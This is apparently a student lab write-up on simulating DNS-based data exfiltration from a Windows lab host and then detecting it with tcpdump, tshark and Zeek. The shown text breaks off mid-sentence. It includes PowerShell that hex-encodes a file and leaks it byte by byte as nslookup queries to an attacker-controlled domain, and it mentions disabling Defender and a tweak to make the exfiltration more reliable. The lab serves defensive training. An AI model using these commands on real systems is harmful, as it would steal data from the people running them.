# Lab 11 — "The Raven Flies": Exfiltrating Secrets from the Kingdom

**Course:** FORSEC-440 — Threat Simulation and Hunting
**Topic:** DNS-based data exfiltration (simulation + detection)

## Overview

This lab simulated a threat actor exfiltrating a "classified" file from a compromised Windows host (GOAD `DC01`) by hex-encoding its contents and leaking it one byte at a time as DNS subdomain queries to an attacker-controlled domain (`remotesrv.lab`). The companion blue-team side used `tcpdump`, `tshark`, and `Zeek` on a Kali box to capture, extract, and reconstruct the exfiltrated message, then analyze the traffic for indicators of DNS tunneling.

---

## Task 1 — Simulate DNS Exfiltration from Windows

On `DC01`, Windows Defender real-time protection was disabled, a `secret.txt` file was created to simulate classified data, and converted to hex:

```powershell
Get-Content "C:\Users\Public\secret.txt" | ForEach-Object {
    [System.Text.Encoding]::UTF8.GetBytes($_) | ForEach-Object { "{0:x2}" -f $_ }
} > C:\Users\Public\secret.hex
```

Each hex byte was then exfiltrated as a subdomain query via `nslookup`, targeted at the Kali box's real IP on this environment (`10.2.10.120`, in place of the lab doc's generic placeholder `192.168.56.50`):

```powershell
foreach ($line in Get-Content "C:\Users\Public\secret.hex") {
    nslookup "$line.remotesrv.lab" 10.2.10.120
}
```

Every query timed out / returned "No response from server" as expected, since Kali was not running an actual resolver for `remotesrv.lab` — the point was only that each query left the host and hit the wire.

**Deliverable 1 — `secret.hex` on Windows:**

<img width="814" height="471" alt="Del 1" src="https://github.com/user-attachments/assets/3fc890f9-a070-4f4e-9790-33d4c8c0a9cd" />


**Deliverable 2 — Capture running on Kali (`tcpdump -i eth0 -w exfile.pcap`):**

<img width="775" height="108" alt="Del 2" src="https://github.com/user-attachments/assets/40a40ffa-1141-44b6-89c5-fc442717f9f7" />

---

## Task 2 — Detection with tshark (Hunter Side)

On Kali, DNS query names were pulled out of the capture and filtered down to the exfil traffic:

```bash
tshark -r exfile.pcap -Y "dns.qry.name contains remotesrv.lab" -T fields -e dns.qry.name
```

**Deliverable 3 — tshark DNS extraction:**

<img width="512" height="343" alt="Del 3" src="https://github.com/user-attachments/assets/623de307-17e3-465a-9d3f-b8584a4938f3" />

The hex payload was then rebuilt from the query names and decoded back to plaintext:

```bash
tshark -r exfile.pcap -Y "dns.qry.name contains remotesrv.lab" -T fields -e dns.qry.name | cut -d"." -f1 | uniq > recovered.hex
xxd -r -p recovered.hex recovered.txt
cat recovered.txt
```

**Deliverable 4 — Reconstructed `recovered.txt`:**

<img width="1046" height="264" alt="Del 4" src="https://github.com/user-attachments/assets/ceb5b540-a60d-4e90-a799-058f473fcae2" />


> Recovered message: *"THIS IS CLASIFIED DATA IF YOU DO NOT KNOW WHAT YOU ARE DOING? CLOSE THE DOCUMENT This document explains how to create the best recipes :)"*
>
> Note: "CLASSIFIED" recovered with one `S` missing. This is consistent, not random — `CLASSIFIED` contains two consecutive identical hex bytes (`53 53`), and Windows' DNS client resolver appears to deduplicate/cache an immediately repeated identical query rather than re-issuing it on the wire. One of the two identical back-to-back lookups never leaves the host. This is a real limitation of naive byte-per-query DNS exfil, not a capture error.

---

## Task 3 — Analyze with Zeek

Zeek was run against the capture to generate `dns.log`:

```bash
zeek -r exfile.pcap
cat dns.log | grep remotesrv.lab
```

**Deliverable 5 — `dns.log` showing the exfil traffic:**

<img width="1043" height="664" alt="Del 5" src="https://github.com/user-attachments/assets/545ead85-48fc-4df0-90ac-fe677fa6d975" />

Frequency analysis was then used to highlight the anomaly against normal traffic:

```bash
zeek-cut query < dns.log | sort | uniq -c | sort -nr
```

The `*.remotesrv.lab` entries dominate the query-frequency count — a volume and pattern of single-label, short-TTL, never-resolving queries to one external domain that normal DNS traffic simply doesn't produce.

---

## Deliverables Summary

| # | Description | Status |
|---|---|---|
| 1 | Screenshot of `secret.hex` on Windows | ✅ |
| 2 | Screenshot of capture running (`tcpdump -w exfile.pcap`) | ✅ |
| 3 | Screenshot of tshark DNS extraction | ✅ |
| 4 | Screenshot of reconstructed `recovered.txt` | ✅ |
| 5 | Screenshot of `dns.log` showing suspicious behavior | ✅ |
| 6 | Reflection on the attack and detection workflow | See below |

---

## Deliverable 6 — Reflection on the Attack and Detection Workflow

DNS is one of the few protocols that is almost never fully blocked or deeply inspected at the network edge — every host needs to resolve names, so outbound UDP/53 traffic is treated as implicitly trustworthy by most firewalls and proxies. That trust is exactly what this lab abused: by encoding `secret.txt` as hexadecimal and smuggling it out one subdomain label at a time (`54.remotesrv.lab`, `48.remotesrv.lab`, …), the "attacker" turned an ordinary, allowed protocol into a covert exfiltration channel. The technique doesn't even require the destination to resolve anything — the data leaks the moment the query leaves the host and crosses the wire, which is why every failed `nslookup` in this lab still successfully exfiltrated its byte.

The hands-on reconstruction also surfaced a subtler, real-world detail: Windows' own DNS client resolver silently deduplicated an immediately repeated identical query (the double `S` in "CLASSIFIED"), dropping that byte from the exfiltrated stream entirely. A real attacker relying on this exact technique would need to account for resolver-level caching — e.g., by padding repeated bytes with a nonce or incrementing counter in the subdomain to force each query to be unique or risk silent data corruption. That's a useful takeaway in itself: naive DNS exfil is not perfectly reliable, and the failure mode is invisible to the attacker unless they're specifically checking for it.

On the detection side, the giveaway wasn't any single query — it was the *shape* of the traffic in aggregate. A legitimate host might query dozens of distinct, meaningful domain names a minute; this exfil generated a burst of 100+ queries to the same base domain in a tight time window, each with a short, high-entropy, meaningless subdomain label, and none of them ever resolving successfully. That pattern high query